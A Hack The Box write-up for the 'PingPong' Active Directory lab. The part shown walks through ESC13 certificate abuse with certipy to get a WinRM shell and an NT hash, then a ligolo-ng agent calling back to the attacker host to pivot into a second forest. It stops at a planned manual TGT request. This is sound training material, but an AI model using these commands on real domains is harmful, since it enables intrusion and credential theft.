---
title: "HTB PingPong"
date: 2026-11-10 00:35:00 +0000
categories: [WriteUps, Hack The Box, Active Directory, Insane]
tags: []
image: /assets/img/writeups/htb-pingpong/PingPong.jpeg
---

`PingPong` is an Insane Windows machine spanning two Active Directory forests, `PING.HTB` and `PONG.HTB`, connected by a bidirectional trust. The attack starts with the provided `c.roberts` credentials. An **AD CS ESC13** misconfiguration allows us to request a `TemporaryWinRM` certificate and obtain a WinRM session on `DC1`. From there, a **Ligolo-ng** tunnel exposes the second forest, where cross-forest group ownership lets us read the password of `Pong_gMSA$`. Its **JEA** history leaks `C.Carlssen`'s credentials, and his membership in `IT SERVICE ADMINS` gives **GenericWrite** over `svc_sql`.

After abusing **RBCD** to impersonate `c.adam` to the MSSQL service, `xp_cmdshell` runs as `svc_sql`, whose `SeImpersonatePrivilege` is abused with **EfsPotato** to obtain `NT AUTHORITY\SYSTEM` on `DC2`. The SYSTEM context adds `C.Carlssen` to `Domain Admins`, allowing a targeted **DCSync** for `R.Martinelli`. That account is a member of the `CA Managers` group in `PING.HTB`, so **AD CS ESC4** is used against the `SmartcardAuthentication` template to impersonate `Administrator`, retrieve `root.txt`, and dump the PING domain hashes.

---
## Reconnaissance

We’ll start with a full port scan of the IP stored in the `IP` variable using `rustscan`. After that we’ll also run the version and default script scan that `Nmap` ships with.

Looking at the results we can see a bunch of ports that usually point to a Domain Controller. The ones that stand out the most are:

|Port|Service|
|---|---|
|53|DNS|
|88|Kerberos|
|389|LDAP|
|445|SMB|
|636|LDAPS|
|5985|WinRM|

```sh
❯ rustscan -a $IP --no-banner --ulimit 1000 -r 1-65535 -- -A -sCV -o nmapresult.txt

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-04-26 17:53:26Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Issuer: commonName=ping-DC1-CA/domainComponent=ping
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Issuer: commonName=ping-DC1-CA/domainComponent=ping
2179/tcp  open  vmrdp?        syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Issuer: commonName=ping-DC1-CA/domainComponent=ping
3269/tcp  open  ssl/ldap      syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: ping.htb0., Site: Default-First-Site-Name)
| ssl-cert: Subject:
| Subject Alternative Name: DNS:dc1.ping.htb, DNS:ping.htb, DNS:PING
| Issuer: commonName=ping-DC1-CA/domainComponent=ping
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49668/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49670/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
51595/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
51678/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
51694/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
54075/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
```

We’ll grab the hostname and its domain with `NetExec`, pointing at the `LDAP` service without any credentials.

```sh
❯ nxc ldap $IP
LDAP        10.129.245.56   389    DC1              [*] None (name:DC1) (domain:ping.htb) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
```

Once we have the DC hostname and its domain, we’ll run a tool called `iRealm`. This one takes care of writing a proper `/etc/krb5.conf` in case we need Kerberos auth, and it also syncs our clock with the `Key Distribution Center (KDC)` (usually the DC itself) so we don’t hit clock skew errors like `KRB_AP_ERR_SKEW`.

Lastly, it also updates our `/etc/hosts` so the machine and domain names resolve properly.

```sh
❯ iRealm -i $IP -d ping.htb -n DC1 --sync-time --force

  _ _____            _
 (_)  __ \          | |
  _| |__) |___  __ _| |_ __ ___
 | |  _  // _ \/ _` | | `_ ` _ \
 | | | \ \  __/ (_| | | | | | | |
 |_|_|  \_\___|\__,_|_|_| |_| |_|


🌐 Saved in /root/.adenv:
   DC_IP=10.129.245.56   FQDN=DC1.ping.htb   HOSTNAME=DC1   DOMAIN=ping.htb

🗂️  Backup saved as /etc/hosts.bak
✅ Added to /etc/hosts!

🗂️  Backup saved as /etc/krb5.conf.bak
🧹 Replacing /etc/krb5.conf...

🎉 Done! Hosts and Kerberos config updated.

⏰ Syncing time with DC...

⚠️  Important Note regarding faketime:
   - You will be dropped into a faked time subshell. To return to normal time, type 'exit'.
   - DO NOT run iRealm with --sync-time again inside this shell to avoid nesting issues.
   - To apply this exact time sync to a NEW terminal, simply run:
     faketime "$(rdate -n 10.129.245.56 -p | awk '{print $2, $3, $4}' | date -f - '+%Y-%m-%d %H:%M:%S')" zsh
```

The command writes the required hostname mapping and Kerberos realm configuration. We'll verify both files before continuing.

```sh
❯ cat /etc/hosts
127.0.0.1       localhost

::1     localhost ip6-localhost ip6-loopback
fe00::  ip6-localnet
ff00::  ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
127.0.0.1       htb

10.129.245.56   DC1.ping.htb ping.htb DC1
```


```sh
❯  cat /etc/krb5.conf
[libdefaults]
    default_realm = PING.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false
    ticket_lifetime = 24h
    renew_lifetime = 7d
    forwardable = true
    rdns = false

[realms]
    PING.HTB = {
        kdc = DC1.ping.htb
        admin_server = DC1.ping.htb
    }

[domain_realm]
    .ping.htb = PING.HTB
    ping.htb = PING.HTB
```

> As is common in real-life pentests, we start the PingPong box with credentials for the account `c.roberts` / `AssumedBreach123`.
{: .prompt-info }

Trying to validate the account with `NetExec`, we hit this error: `STATUS_NOT_SUPPORTED`. That tells us NTLM auth is disabled, so we have to switch to Kerberos auth.

With `NetExec`, using Kerberos is just a matter of adding the `-k` flag and its credentials, whether that’s an NTLM hash for `Pass-the-Hash (PtH)` or plaintext creds. `NetExec` doesn’t need us to request a TGT (`.ccache`) and export it in `KRB5CCNAME`; if we do have one, we just point at it with `--use-kcache`.

We can finally confirm that `c.roberts`'s credentials are valid for the `ping.htb` domain.

```sh
❯ nxc ldap $FQDN -u 'c.roberts' -p 'AssumedBreach123'
LDAP        DC1.ping.htb   389    DC1              [*] None (name:DC1) (domain:ping.htb) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
LDAP        DC1.ping.htb   389    DC1              [-] ping.htb\c.roberts:AssumedBreach123 STATUS_NOT_SUPPORTED
```

The failure is expected: this first request uses the default NTLM path, and the DC advertises `NTLM:False`. We repeat the same validation with Kerberos enabled so the result tests the actual authentication method available on the target.


```sh
❯ nxc ldap $FQDN -u 'c.roberts' -p 'AssumedBreach123' -k
LDAP        DC1.ping.htb    389    DC1              [*] None (name:DC1) (domain:ping.htb) (signing:Unknown) (channel binding:Unknown) (NTLM:False)
LDAP        DC1.ping.htb    389    DC1              [+] ping.htb\c.roberts:AssumedBreach123
```

---

## Domain Enumeration

We'll enumerate the domain with [DACLhound](https://github.com/gzzcoo/DACLhound).

`DACLhound` is a custom BloodHound-like tool focused on Active Directory enumeration and ACL analysis. It includes many features that are not available, or are not shown with the same level of detail, in standard BloodHound, such as explicit `WriteProperty` permissions, ACLs, `Foreign Security Principals (FSPs)`, group memberships, trusts and certificate templates.

```sh
❯ daclhound collect --host DC1.ping.htb -d ping.htb -u 'c.roberts' -p 'AssumedBreach123' -k
[*] Collecting computers DACLs from DC1.ping.htb
[*] Collecting containers DACLs from DC1.ping.htb
[*] Collecting domain DACLs from DC1.ping.htb
[*] Collecting foreign-security-principals DACLs from DC1.ping.htb
[*] Collecting gpos DACLs from DC1.ping.htb
[*] Collecting groups DACLs from DC1.ping.htb
[*] Collecting ous DACLs from DC1.ping.htb
[*] Collecting sites DACLs from DC1.ping.htb
[*] Collecting domain trusts from DC1.ping.htb
[*] Collecting users DACLs from DC1.ping.htb
[*] Collecting ADCS certificate templates from DC1.ping.htb
[*] Collecting ADCS enterprise CAs from DC1.ping.htb
[*] Collecting ADCS root CAs from DC1.ping.htb
[*] Collecting ADCS issuance policy OIDs from DC1.ping.htb
[*] Collecting ADCS PKI containers from DC1.ping.htb
[*] Collecting ADCS NTAuth store from DC1.ping.htb
[+] Objects: 257 | ACEs: 3319 | Trustees: 14 | ADCS findings: 3
[+] Graph: ping.htb.json
```

`DACLhound` collected 257 objects, 3,319 ACEs and three AD CS findings. The graph is written to `ping.htb.json`, which we can open with the local viewer to reason about ownership, delegation and certificate-based attack paths.


```sh
❯  daclhound graph start --input ping.htb.json
[+] DACLhound graph started at http://127.0.0.1:8765/ (PID 1552)
[+] Stop it with: DACLhound.py graph stop
```

Looking at the DACLhound viewer, we can see several interesting findings.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261109235751.png)


- The `PING.HTB` domain has a **bidirectional trust** with `PONG.HTB`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261109235847.png)

- One object can read the password of `GMSA$@PING.HTB`, but its name is not shown. It may belong to the other domain.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261109235948.png)

- We can see three principals (`M.WALLACE@PING.HTB`, `P.PAUL@PING.HTB`, and a **Foreign Security Principal**) as members of `CA MANAGERS@PING.HTB`, which may give us a route to **AD CS ESC4**.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261111005353.png)

- We also see that `DOMAIN USERS@PING.HTB` have access to an **AD CS ESC13** path linked to a group called `TEMPWINRM@PING.HTB`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110000147.png)


We can verify the **AD CS ESC13** finding manually with `certipy`. By supplying the password together with `-k`, `certipy` handles Kerberos authentication for us, so there is no need to request a TGT and export it through `KRB5CCNAME`.

The important part of the output is the `TemporaryWinRM` template. It is enabled, supports client authentication, allows enrollment by `Domain Users`, and has an issuance policy linked to `TempWinRMAccess`. Certipy therefore reports ESC13, meaning a normal domain user can obtain a certificate that grants membership in the WinRM-related group.


```sh
❯ certipy find -u c.roberts@ping.htb -p 'AssumedBreach123' -k -dc-ip $DC_IP -dns-tcp -ns $DC_IP -target DC1.ping.htb -dc-host DC1 -stdout -vulnerable
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] KRB5CCNAME environment variable not set
[*] Finding certificate templates
[*] Found 35 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 13 enabled certificate templates
[*] Finding issuance policies
[*] Found 20 issuance policies
[*] Found 1 OID linked to a template
[*] Retrieving CA configuration for 'ping-DC1-CA' via RRP
[-] Failed to connect to remote registry: [Errno Connection error (192.168.2.1:445)] timed out
[-] Use -debug to print a stacktrace
[!] Failed to get CA configuration for 'ping-DC1-CA' via RRP: 'NoneType' object has no attribute 'request'
[!] Use -debug to print a stacktrace
[!] Could not retrieve configuration for 'ping-DC1-CA'
[*] Checking web enrollment for CA 'ping-DC1-CA' @ 'dc1.ping.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : ping-DC1-CA
    DNS Name                            : dc1.ping.htb
    Certificate Subject                 : CN=ping-DC1-CA, DC=ping, DC=htb
    Certificate Serial Number           : 6F8E726EEFA64B894CE82D498BC27632
    Certificate Validity Start          : 2026-04-20 18:54:41+00:00
    Certificate Validity End            : 2126-04-20 19:04:41+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Unknown
    Request Disposition                 : Unknown
    Enforce Encryption for Requests     : Unknown
    Active Policy                       : Unknown
    Disabled Extensions                 : Unknown
Certificate Templates
  0
    Template Name                       : TemporaryWinRM
    Display Name                        : Temporary WinRM
    Certificate Authorities             : ping-DC1-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : False
    Certificate Name Flag               : SubjectAltRequireUpn
                                          SubjectRequireDirectoryPath
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
                                          AutoEnrollment
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2025-12-23T17:19:28+00:00
    Template Last Modified              : 2025-12-27T21:12:15+00:00
    Issuance Policies                   : 1.3.6.1.4.1.311.21.8.5808481.4086498.12600997.2067446.8927163.214.489503.1996623
    Linked Groups                       : CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb
    Permissions
      Enrollment Permissions
        Enrollment Rights               : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
      Object Control Permissions
        Owner                           : PING.HTB\Administrator
        Full Control Principals         : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Owner Principals          : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Dacl Principals           : PING.HTB\Domain Admins
                                          PING.HTB\Enterprise Admins
        Write Property Enroll           : PING.HTB\Domain Admins
                                          PING.HTB\Domain Users
                                          PING.HTB\Enterprise Admins
    [+] User Enrollable Principals      : PING.HTB\Domain Users
    [!] Vulnerabilities
      ESC13                             : Template allows client authentication and issuance policy is linked to group 'CN=TempWinRMAccess,CN=Users,DC=ping,DC=htb'.
```

----
## Shell as C.Roberts on DC1.ping.htb

### Abusing AD CS ESC13 for WinRM Access

We'll request a certificate from the vulnerable **AD CS ESC13** template.


> If the following error appears, run the command again:
> `Failed to connect to endpoint mapper: Could not connect: timed out`
{: .prompt-danger }

```sh
❯ certipy req -u c.roberts@ping.htb -p 'AssumedBreach123' -k -dc-ip $DC_IP -dns-tcp -ns $DC_IP -target DC1.ping.htb -dc-host DC1 -ca 'ping-DC1-CA' -template 'TemporaryWinRM'
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] KRB5CCNAME environment variable not set
[*] Requesting certificate via RPC
[*] Request ID is 17
[*] Successfully requested certificate
[*] Got certificate with UPN 'C.Roberts@ping.htb'
[*] Certificate object SID is 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Saving certificate and private key to 'c.roberts.pfx'
[*] Wrote certificate and private key to 'c.roberts.pfx'
```

The request succeeds and produces `c.roberts.pfx`, containing the private key and the certificate issued through `TemporaryWinRM`. We can use it for PKINIT authentication and obtain a Kerberos ticket without knowing any additional password.


We'll authenticate with `c.roberts`'s PFX certificate.


```sh
❯ certipy auth -pfx c.roberts.pfx -username 'c.roberts' -domain ping.htb -dc-ip $DC_IP
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'C.Roberts@ping.htb'
[*]     Security Extension SID: 'S-1-5-21-750635624-2058721901-1932338391-2617'
[*] Using principal: 'c.roberts@ping.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'c.roberts.ccache'
[*] Wrote credential cache to 'c.roberts.ccache'
[*] Trying to retrieve NT hash for 'c.roberts'
[*] Got hash for 'c.roberts@ping.htb': aad3b435b51404eeaad3b435b51404ee:2475be69d40e815588a85fd89c7a439d
```

Certipy successfully performs PKINIT and saves `c.roberts.ccache`. With this TGT it lets us authenticate to WinRM.


We'll rename the ccache so it is clear that this one is intended for WinRM. It was obtained through **ESC13**, which was linked to the `TemporaryWinRM` group.


```sh
❯ mv c.roberts.ccache c.roberts_winrm.ccache
```

We are now connected to `DC1.PING.HTB` as `c.roberts` over WinRM. The WinRM connection succeeds and the hostname confirms that the certificate-based access reaches `DC1`.

```sh
❯ KRB5CCNAME=c.roberts_winrm.ccache evil-winrm -i DC1.ping.htb -r ping.htb

Evil-WinRM shell v3.7

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\C.Roberts\Documents> hostname
dc1
```

---
## Auth as Pong_gMSA$
### Internal Enumeration

The next step is to inspect the interfaces because the `192.168.2.0/24` network shown below is not directly reachable from our attacking host.

We'll check the network interfaces.

```powershell
*Evil-WinRM* PS C:\Users\C.Roberts\Documents> ipconfig /all

Windows IP Configuration

   Host Name . . . . . . . . . . . . : dc1
   Primary Dns Suffix  . . . . . . . : ping.htb
   Node Type . . . . . . . . . . . . : Hybrid
   IP Routing Enabled. . . . . . . . : No
   WINS Proxy Enabled. . . . . . . . : No
   DNS Suffix Search List. . . . . . : ping.htb
                                       .htb

Ethernet adapter vEthernet (Switch01):

   Connection-specific DNS Suffix  . :
   Description . . . . . . . . . . . : Hyper-V Virtual Ethernet Adapter #2
   Physical Address. . . . . . . . . : 00-15-5D-16-86-01
   DHCP Enabled. . . . . . . . . . . : No
   Autoconfiguration Enabled . . . . : Yes
   IPv4 Address. . . . . . . . . . . : 192.168.2.1(Preferred)
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 0.0.0.0
   DNS Servers . . . . . . . . . . . : 127.0.0.1
                                       192.168.2.2
   NetBIOS over Tcpip. . . . . . . . : Enabled

Ethernet adapter Ethernet0 2:

   Connection-specific DNS Suffix  . : .htb
   Description . . . . . . . . . . . : vmxnet3 Ethernet Adapter
   Physical Address. . . . . . . . . : A2-DE-AD-C0-65-2A
   DHCP Enabled. . . . . . . . . . . : Yes
   Autoconfiguration Enabled . . . . : Yes
   IPv4 Address. . . . . . . . . . . : 10.129.245.56(Preferred)
   Subnet Mask . . . . . . . . . . . : 255.255.0.0
   Lease Obtained. . . . . . . . . . : Monday, November 9, 2026 10:45:54 PM
   Lease Expires . . . . . . . . . . : Monday, November 9, 2026 11:45:54 PM
   Default Gateway . . . . . . . . . : 10.129.0.1
   DHCP Server . . . . . . . . . . . : 10.10.10.2
   DNS Servers . . . . . . . . . . . : 127.0.0.1
   NetBIOS over Tcpip. . . . . . . . : Enabled
```

The machine has two relevant interfaces: the external HTB address `10.129.245.56` and an internal `192.168.2.1/24` interface whose DNS points to `192.168.2.2`. That internal address is the clue that the second forest is reachable through `DC1` and will require a pivot.

As mentioned earlier, `PING.HTB` has a bidirectional trust with `PONG.HTB`.

```powershell
*Evil-WinRM* PS C:\Users\C.Roberts\Documents> Get-ADTrust -Filter *


Direction               : BiDirectional
DisallowTransivity      : False
DistinguishedName       : CN=pong.htb,CN=System,DC=ping,DC=htb
ForestTransitive        : True
IntraForest             : False
IsTreeParent            : False
IsTreeRoot              : False
Name                    : pong.htb
ObjectClass             : trustedDomain
ObjectGUID              : 9a2b2e25-3586-4896-a661-f1f3c3db71de
SelectiveAuthentication : False
SIDFilteringForestAware : False
SIDFilteringQuarantined : False
Source                  : DC=ping,DC=htb
Target                  : pong.htb
TGTDelegation           : False
TrustAttributes         : 8
TrustedPolicy           :
TrustingPolicy          :
TrustType               : Uplevel
UplevelOnly             : False
UsesAESKeys             : False
UsesRC4Encryption       : False
```

The trust is bidirectional and forest-transitive, so a principal from `PING.HTB` can be recognized by `PONG.HTB`. We still need network reachability to the second DC, which is why we set up the tunnel before attempting cross-forest LDAP or Kerberos operations.

---
### Pivoting to the PONG Forest through ligolo-ng

We'll set up a tunnel and enumerate the other forest.


> My helper launches the `ligolo-ng` proxy directly.
>
>We first verify that the helper resolves to the expected proxy binary:
>
>```sh
>❯ which ligolo-ng
>/usr/local/bin/ligolo-ng
>
>❯ ls -l /usr/local/bin/ligolo-ng
>lrwxrwxrwx root root 26 B Wed Mar  4 23:48:58 2026  /usr/local/bin/ligolo-ng ⇒ /opt/tools/ligolo-ng/proxy
>```
{: .prompt-info }

```sh
❯ ligolo-ng -selfcert -laddr 0.0.0.0:11601 -nobanner
INFO[0000] Loading configuration file ligolo-ng.yaml
WARN[0000] daemon configuration file not found. Creating a new one...
? Enable Ligolo-ng WebUI? No
WARN[0001] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
ERRO[0001] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate
INFO[0001] Listening on 0.0.0.0:11601
ligolo-ng »
```

The proxy is now listening on `0.0.0.0:11601` with a self-signed certificate.


We'll upload the Ligolo-ng `agent.exe` on `DC1.ping.htb`.


```powershell
*Evil-WinRM* PS C:\ProgramData> upload agent.exe

Warning: Remember that in docker environment all local paths should be at /data and it must be mapped correctly as a volume on docker run command

Info: Uploading /root/HackTheBox/Labs/ActiveDirectory/Insane/PingPong/content/agent.exe to C:\ProgramData\agent.exe

Data: 9833128 bytes of 9833128 bytes copied

Info: Upload successful!
```

We'll connect the agent to our Ligolo-ng proxy.

```powershell
*Evil-WinRM* PS C:\ProgramData> Start-Process -FilePath "C:\ProgramData\agent.exe" -ArgumentList "-connect 10.10.16.193:11601 -ignore-cert" -NoNewWindow
```

The agent connects outbound from `DC1` to our listener, avoiding the need for an inbound connection to the internal interface. In the proxy session, selecting the agent and adding an autoroute makes `192.168.2.0/24` available through the new `ligolo` interface.

Once the session reaches the proxy, we'll select it and use `autoroute` to add the `192.168.2.1/24` subnet. We'll give the interface a name and start the tunnel.

```sh
❯ ligolo-ng -selfcert -laddr 0.0.0.0:11601 -nobanner
INFO[0000] Loading configuration file ligolo-ng.yaml
WARN[0000] daemon configuration file not found. Creating a new one...
? Enable Ligolo-ng WebUI? No
WARN[0001] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC!
ERRO[0001] Certificate cache error: acme/autocert: certificate cache miss, returning a new certificate
INFO[0001] Listening on 0.0.0.0:11601
ligolo-ng » INFO[0306] Agent joined.                                 id=00155d168601 name="PING\\C.Roberts@dc1" remote="10.129.245.56:49425"
ligolo-ng » session
? Specify a session : 1 - PING\C.Roberts@dc1 - 10.129.245.56:49425 - 00155d168601
[Agent : PING\C.Roberts@dc1] » autoroute
? Select routes to add: 192.168.2.1/24
? Create a new interface or use an existing one? Create a new interface
? Enter interface name (leave empty for random name): ligolo
INFO[0335] Using custom interface name: ligolo
INFO[0335] Interface ligolo configured (will be created on tunnel start)
INFO[0335] Creating routes for ligolo...
? Start the tunnel? Yes
INFO[0336] Starting tunnel to PING\C.Roberts@dc1 (00155d168601)
[Agent : PING\C.Roberts@dc1] »
```


The route is established through the `PING\C.Roberts@dc1` agent. We can now scan the internal subnet from the attacker side and distinguish `DC1` in `PING.HTB` from `DC2` in `PONG.HTB`.

The route is working, and we can now see the Domain Controller for the `PONG.HTB` forest.


```sh
❯ nxc smb 192.168.2.0/24
SMB         192.168.2.1     445    dc1              [*]  x64 (name:dc1) (domain:ping.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
SMB         192.168.2.2     445    DC2              [*]  x64 (name:DC2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False) (DC:True)
Running nxc against 256 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

The scan confirms `192.168.2.2` is `DC2.pong.htb`, a Domain Controller in the second forest. We add both internal names to the local resolver configuration before using Kerberos, because the realm and service names must match the hostnames in the tickets.

We'll add the new forest to `/etc/hosts` and `/etc/krb5.conf`.

```sh
❯ iRealm -i 192.168.2.2 -d pong.htb -n DC2 --cross-forest --force

  _ _____            _
 (_)  __ \          | |
  _| |__) |___  __ _| |_ __ ___
 | |  _  // _ \/ _` | | `_ ` _ \
 | | | \ \  __/ (_| | | | | | | |
 |_|_|  \_\___|\__,_|_|_| |_| |_|


🌲 Cross-forest target saved in /root/.adenv:
   CROSS_DC_IP=192.168.2.2   CROSS_FQDN=DC2.pong.htb   CROSS_HOSTNAME=DC2   CROSS_DOMAIN=pong.htb

🗂️  Backup saved as /etc/hosts.bak
✅ Added to /etc/hosts!

🗂️  Backup saved as /etc/krb5.conf.bak
🌲 Adding Cross-Forest config to /etc/krb5.conf...

🎉 Done! Hosts and Kerberos config updated.

⏳ Time sync skipped.

 Exit...
```

`iRealm --cross-forest` adds the `PONG` realm, so the generated configuration now contains both `PING.HTB` and `PONG.HTB` KDC definitions.

The configuration now looks like this.

```sh
❯ cat /etc/hosts
127.0.0.1       localhost

::1     localhost ip6-localhost ip6-loopback
fe00::  ip6-localnet
ff00::  ip6-mcastprefix
ff02::1 ip6-allnodes
ff02::2 ip6-allrouters
127.0.0.1       htb

10.129.245.56   DC1.ping.htb ping.htb DC1
192.168.2.2     DC2.pong.htb pong.htb DC2
```

```sh
❯ cat /etc/krb5.conf
[libdefaults]
    default_realm = PING.HTB
    dns_lookup_realm = false
    dns_lookup_kdc = false
    ticket_lifetime = 24h
    renew_lifetime = 7d
    forwardable = true
    rdns = false

[realms]
    PONG.HTB = {
        kdc = DC2.pong.htb
        admin_server = DC2.pong.htb
    }
    PING.HTB = {
        kdc = DC1.ping.htb
        admin_server = DC1.ping.htb
    }

[domain_realm]
    .pong.htb = PONG.HTB
    pong.htb = PONG.HTB
    .ping.htb = PING.HTB
    ping.htb = PING.HTB
```

The cross-forest configuration maps `DC2.pong.htb` to the `PONG.HTB` realm while preserving `DC1.ping.htb` as the `PING.HTB` KDC. This lets us request Kerberos service tickets in PONG while authenticating with the trusted PING principal.

---
### Cross-Forest Domain Enumeration

We'll verify that the bidirectional trust works between `PING.HTB` and `PONG.HTB`. The `c.roberts` user successfully authenticates to `PONG.HTB`.


```sh
❯ nxc ldap DC2.pong.htb -u 'c.roberts' -p 'AssumedBreach123' -d ping.htb -k
LDAP        DC2.pong.htb    389    DC2              [*] None (name:DC2) (domain:ping.htb) (signing:Unknown) (channel binding:No TLS cert) (NTLM:False)
LDAP        DC2.pong.htb    389    DC2              [+] ping.htb\c.roberts:AssumedBreach123
```

We can therefore collect `PONG` objects with the `PING` credentials. We'll run `DACLhound` against the second forest as well.

```sh
❯ daclhound collect --host DC2.pong.htb -d ping.htb -u 'c.roberts' -p 'AssumedBreach123' -k
[*] Collecting computers DACLs from DC2.pong.htb
[*] Collecting containers DACLs from DC2.pong.htb
[*] Collecting domain DACLs from DC2.pong.htb
[*] Collecting foreign-security-principals DACLs from DC2.pong.htb
[*] Collecting gpos DACLs from DC2.pong.htb
[*] Collecting groups DACLs from DC2.pong.htb
[*] Collecting ous DACLs from DC2.pong.htb
[*] Collecting sites DACLs from DC2.pong.htb
[*] Collecting domain trusts from DC2.pong.htb
[*] Collecting users DACLs from DC2.pong.htb
[*] Collecting ADCS certificate templates from DC2.pong.htb
[i] No ADCS certificate templates found; continuing
[*] Collecting ADCS enterprise CAs from DC2.pong.htb
[i] No ADCS enterprise CAs found; continuing
[*] Collecting ADCS root CAs from DC2.pong.htb
[i] No ADCS root CAs found; continuing
[*] Collecting ADCS issuance policy OIDs from DC2.pong.htb
[*] Collecting ADCS PKI containers from DC2.pong.htb
[*] Collecting ADCS NTAuth store from DC2.pong.htb
[!] ADCS NTAuth store collection warning: noSuchObject — Reason:(ERROR_DS_OBJ_NOT_FOUND) Directory object not found.; continuing
[+] Objects: 208 | ACEs: 3014 | Trustees: 14 | ADCS findings: 0
[+] Graph: pong.htb.json
```

The second collection finds 208 objects and 3,014 ACEs. We can now combine both JSON files in `DACLhound`. If objects from `PING.HTB` and `PONG.HTB` are related through trusts, foreign security principals, group memberships or ACLs, `DACLhound` resolves and joins those relationships in the same graph.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110002551.png)

After marking `c.roberts` as **Owned**, combining both JSON files reveals several interesting cross-forest relationships.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110010128.png)

- The `IT SERVICE ADMINS@PONG.HTB` group, made up of `P.SANCHEZ@PONG.HTB`, `R.RUPERT@PONG.HTB`, and `C.CARLSSEN@PONG.HTB`, has **GenericWrite** over three service accounts: `SVC_LDAP@PONG.HTB`, `SVC_PRINT@PONG.HTB`, and `SVC_SQL@PONG.HTB`. The latter appears to be SQLAdmin for the MSSQL service on `DC2$@PONG.HTB`. `C.CARLSSEN@PONG.HTB` is also a member of `REMOTE MANAGEMENT USERS@PONG.HTB`, so WinRM access to `PONG.HTB` may be possible.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110005319.png)

- The user `C.ROBERTS@PING.HTB` is a member of `IT@PING.HTB`. This group owns `GMSA MANAGERS@PONG.HTB`, and that group can read the passwords of `GMSA$@PING.HTB` and `PONG_GMSA$@PONG.HTB`.

![image](/assets/img/writeups/htb-pingpong/Pasted image 20261110010216.png)


`bloodyAD` requests the TGT using RC4 and does not force AES, so we'll request the TGT manually because this KDC only accepts AES.

